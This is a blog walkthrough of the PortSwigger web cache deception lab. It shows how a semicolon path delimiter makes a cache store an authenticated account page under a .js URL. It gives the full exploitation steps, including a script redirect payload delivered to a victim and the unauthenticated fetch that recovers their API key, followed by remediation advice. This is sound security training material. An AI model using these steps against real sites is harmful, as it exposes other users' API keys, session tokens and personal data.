# Web Cache Deception: Exploiting Path Delimiters (PortSwigger lab walkthrough)

Source URL: https://1amrahul.medium.com/web-cache-deception-exploiting-path-delimiters-for-walkthrough-practitioner-0d69b3eb5ce4
Author: Rahul M S (Medium), 2026-07-21 (isAccessibleForFree)
Scraped: 2026-12-24

---

Walkthrough of the PortSwigger "Exploiting path delimiters for web cache deception" lab (PRACTITIONER). Objective: find carlos's API key. Useful for eval mapping.

## The vulnerability
The origin treats `;` as a path delimiter (strips everything after `;`): /my-account;wcd2.js maps to /my-account. The cache treats the full path literally: it sees /my-account;wcd2.js as a static .js file, and caches .js responses with max-age=30. So an authenticated /my-account page gets cached under a .js URL.

## Attack surface
/my-account returns "Your username is: wiener / Your API Key is: <wiener's API key>". Origin ignores content after `;`:
  GET /my-account;wcd2.js   -> 200 (origin maps to /my-account)
  GET /my-account;random.txt -> 200 (same)
Cache headers: X-Cache: miss (not yet cached), Cache-Control: max-age=30, X-Cache: hit (served from cache).

## Exploitation steps
1. Log in as wiener:peter; see your API key at /my-account.
2. Test the semicolon delimiter: GET /my-account;wcd2.js with your session -> 200, X-Cache: miss, your account page in the body.
3. Verify caching: send the same request again within 30s -> X-Cache: hit, Age: N (now cached as a "js file" but containing the account page).
4. Craft the exploit on the exploit server:
   <script>document.location="https://LAB/my-account;wcd2.js"</script>
5. Deliver exploit to victim (carlos): his browser is redirected to /my-account;wcd2.js; the origin strips `;wcd2.js` and serves CARLOS's account page; the cache stores it under the .js URL.
6. Within 30s, request GET /my-account;wcd2.js UNAUTHENTICATED -> X-Cache: hit, body = "Your username is: carlos / Your API Key is: ...".
7. Submit carlos's API key. Solved.

## Flow (why it works)
origin uses `;` as delimiter and ignores content after it; cache doesn't recognize `;` as special and treats the full path as a filename; the `.js` extension triggers the cache rule. The attacker never authenticates as the victim; the cache does the work. Needs social engineering (exploit-server deliver to victim).

## Delimiters to test
`;`, `?`, `#`, `%23` (PortSwigger WCD-lab delimiter list). Different origin/cache stacks recognize different delimiters.

## Impact / remediation
Steal API keys / session tokens / PII of any user whose request gets cached; privesc; auth bypass (cached authenticated content served to the unauthenticated). Fix: cache-key normalization (cache and origin interpret paths and delimiters identically), Cache-Control: no-store on authenticated responses, don't cache by extension when delimiter discrepancies exist, reject/normalize ambiguous paths, vary cache key by Authorization.
